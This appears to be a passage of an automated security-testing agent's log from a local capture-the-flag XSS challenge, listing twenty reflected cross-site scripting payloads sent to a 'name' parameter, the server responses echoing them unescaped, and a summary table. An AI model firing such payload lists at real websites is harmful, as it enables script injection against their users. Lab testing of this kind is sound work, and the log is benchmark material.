GET /page?name=%3Csvg%3E%3Canimate+onbegin%3Dalert%28%27XSS%27%29%3E HTTP/1.1
Host: 127.0.0.1:33087
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36


Full response: /home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261213-205044_pid1683375/temp/http-response-2616972938.txt
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Sun, 13 Dec 2026 12:57:37 GMT
Content-Length: 921


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss14.css">
            <title>Dalgona - Triangle</title>
        </head>
    
        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Failed! Try again!</div>
                    <input type=text name=name placeholder="Enter your name...">
                    <svg>
                </form>
            </div>
        </div>
    </html>

Keyword Match: not found

--- Request #17 ---
URL: http://127.0.0.1:33087/page?name=%3Csvg%3E%3Cset+onbegin%3Dalert%28%27XSS%27%29%3E
Path: /page?name=%3Csvg%3E%3Cset+onbegin%3Dalert%28%27XSS%27%29%3E
HTTPS: false
Status: 200
Size: 947 bytes
Duration: 249ms
request #17 packet (preview):
GET /page?name=%3Csvg%3E%3Cset+onbegin%3Dalert%28%27XSS%27%29%3E HTTP/1.1
Host: 127.0.0.1:33087
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36


Full response: /home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261213-205044_pid1683375/temp/http-response-1460920347.txt
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Sun, 13 Dec 2026 12:57:37 GMT
Content-Length: 947


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss14.css">
            <title>Dalgona - Triangle</title>
        </head>
    
        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Failed! Try again!</div>
                    <input type=text name=name placeholder="Enter your name...">
                    <svg><set onbegin=alert('XSS')>
                </form>
            </div>
        </div>
    </html>

Keyword Match: not found

--- Request #18 ---
URL: http://127.0.0.1:33087/page?name=%3Cx+onmouseover%3Dalert%28%27XSS%27%29%3Ehover
Path: /page?name=%3Cx+onmouseover%3Dalert%28%27XSS%27%29%3Ehover
HTTPS: false
Status: 200
Size: 949 bytes
Duration: 221ms
request #18 packet (preview):
GET /page?name=%3Cx+onmouseover%3Dalert%28%27XSS%27%29%3Ehover HTTP/1.1
Host: 127.0.0.1:33087
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36


Full response: /home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261213-205044_pid1683375/temp/http-response-2131609771.txt
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Sun, 13 Dec 2026 12:57:37 GMT
Content-Length: 949


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss14.css">
            <title>Dalgona - Triangle</title>
        </head>
    
        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Failed! Try again!</div>
                    <input type=text name=name placeholder="Enter your name...">
                    <x onmouseover=alert('XSS')>hover
                </form>
            </div>
        </div>
    </html>

Keyword Match: not found

--- Request #19 ---
URL: http://127.0.0.1:33087/page?name=%3Csvg+onload%3Deval%28name%29%3E
Path: /page?name=%3Csvg+onload%3Deval%28name%29%3E
HTTPS: false
Status: 200
Size: 939 bytes
Duration: 229ms
request #19 packet (preview):
GET /page?name=%3Csvg+onload%3Deval%28name%29%3E HTTP/1.1
Host: 127.0.0.1:33087
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36


Full response: /home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261213-205044_pid1683375/temp/http-response-28345046.txt
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Sun, 13 Dec 2026 12:57:37 GMT
Content-Length: 939


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss14.css">
            <title>Dalgona - Triangle</title>
        </head>
    
        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Failed! Try again!</div>
                    <input type=text name=name placeholder="Enter your name...">
                    <svg onload=eval(name)>
                </form>
            </div>
        </div>
    </html>

Keyword Match: not found

--- Request #20 ---
URL: http://127.0.0.1:33087/page?name=%3Csvg+onload%3Dalert%60XSS%60%3E
Path: /page?name=%3Csvg+onload%3Dalert%60XSS%60%3E
HTTPS: false
Status: 200
Size: 939 bytes
Duration: 214ms
request #20 packet (preview):
GET /page?name=%3Csvg+onload%3Dalert%60XSS%60%3E HTTP/1.1
Host: 127.0.0.1:33087
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36


Full response: /home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261213-205044_pid1683375/temp/http-response-3217608647.txt
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Sun, 13 Dec 2026 12:57:37 GMT
Content-Length: 939


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss14.css">
            <title>Dalgona - Triangle</title>
        </head>
    
        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Failed! Try again!</div>
                    <input type=text name=name placeholder="Enter your name...">
                    <svg onload=alert`XSS`>
                </form>
            </div>
        </div>
    </html>

Keyword Match: not found

=== Results Summary Table ===
Index | Path | Status | Size | Duration | Filter
1 | /page?name=%3Csvg+onload%3Dalert%28%27XSS%27%29%3E | 200 | 941 | 268ms | 
2 | /page?name=%3Csvg+onload%3Dalert%281%29%3E | 200 | 937 | 253ms | 
3 | /page?name=%3Csvg+onload%3Dalert%28document.domain%29%3E | 200 | 951 | 274ms | 
4 | /page?name=%3Csvg+onload%3Dconfirm%28%27XSS%27%29%3E | 200 | 943 | 263ms | 
5 | /page?name=%3Csvg+onload%3Dprompt%28%27XSS%27%29%3E | 500 | 290 | 310ms | 
6 | /page?name=%3Csvg+onload%3Dalert%28%27XSS%27%29+%3E | 200 | 942 | 214ms | 
7 | /page?name=%3Csvg+onload+%3Dalert%28%27XSS%27%29%3E | 200 | 942 | 218ms | 
8 | /page?name=%3Csvg%09onload%3Dalert%28%27XSS%27%29%3E | 200 | 941 | 203ms | 
9 | /page?name=%3Cbody+onload%3Dalert%28%27XSS%27%29%3E | 200 | 942 | 216ms | 
10 | /page?name=%3Cdetails+open+ontoggle%3Dalert%28%27XSS%27%29%3E | 200 | 952 | 230ms | 
11 | /page?name=%3Cmarquee+onstart%3Dalert%28%27XSS%27%29%3E | 200 | 946 | 232ms | 
12 | /page?name=%3Cvideo+onloadstart%3Dalert%28%27XSS%27%29%3E | 200 | 948 | 219ms | 
13 | /page?name=%3Caudio+onloadstart%3Dalert%28%27XSS%27%29%3E | 200 | 926 | 226ms | 
14 | /page?name=%3Cselect+autofocus+onfocus%3Dalert%28%27XSS%27%29%3E | 200 | 955 | 223ms | 
15 | /page?name=%3Ctextarea+autofocus+onfocus%3Dalert%28%27XSS%27%29%3E | 200 | 957 | 214ms | 
16 | /page?name=%3Csvg%3E%3Canimate+onbegin%3Dalert%28%27XSS%27%29%3E | 200 | 921 | 213ms | 
17 | /page?name=%3Csvg%3E%3Cset+onbegin%3Dalert%28%27XSS%27%29%3E | 200 | 947 | 249ms | 
18 | /page?name=%3Cx+onmouseover%3Dalert%28%27XSS%27%29%3Ehover | 200 | 949 | 221ms | 
19 | /page?name=%3Csvg+onload%3Deval%28name%29%3E | 200 | 939 | 229ms | 
20 | /page?name=%3Csvg+onload%3Dalert%60XSS%60%3E | 200 | 939 | 214ms | 

[info] multi-packet summary: requests=20, sent=20, responses=20, filtered=0, errors=0, status=map[200:19 500:1]


ARTIFACT:
- combined: /home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261213-205044_pid1683375/aispace/1_session_20261213_c4da2/task_plan-task2e97acbc-67cb-4ab3-8ce3-0505ec0ea421_flag_获取与风险落档/tool_calls/11_do_http_request_f4_bruteforce_vectors/combined_output.txt
- result: /home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261213-205044_pid1683375/aispace/1_session_20261213_c4da2/task_plan-task2e97acbc-67cb-4ab3-8ce3-0505ec0ea421_flag_获取与风险落档/tool_calls/11_do_http_request_f4_bruteforce_vectors/result.json
``````````

## Artifact Files

- [Combined output](/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261213-205044_pid1683375/aispace/1_session_20261213_c4da2/task_plan-task2e97acbc-67cb-4ab3-8ce3-0505ec0ea421_flag_获取与风险落档/tool_calls/11_do_http_request_f4_bruteforce_vectors/combined_output.txt)
- [Stdout](/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261213-205044_pid1683375/aispace/1_session_20261213_c4da2/task_plan-task2e97acbc-67cb-4ab3-8ce3-0505ec0ea421_flag_获取与风险落档/tool_calls/11_do_http_request_f4_bruteforce_vectors/stdout.txt)
- [Stderr](/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261213-205044_pid1683375/aispace/1_session_20261213_c4da2/task_plan-task2e97acbc-67cb-4ab3-8ce3-0505ec0ea421_flag_获取与风险落档/tool_calls/11_do_http_request_f4_bruteforce_vectors/stderr.txt)
- [Result](/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261213-205044_pid1683375/aispace/1_session_20261213_c4da2/task_plan-task2e97acbc-67cb-4ab3-8ce3-0505ec0ea421_flag_获取与风险落档/tool_calls/11_do_http_request_f4_bruteforce_vectors/result.json)
- [Manifest](/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261213-205044_pid1683375/aispace/1_session_20261213_c4da2/task_plan-task2e97acbc-67cb-4ab3-8ce3-0505ec0ea421_flag_获取与风险落档/tool_calls/11_do_http_request_f4_bruteforce_vectors/manifest.json)
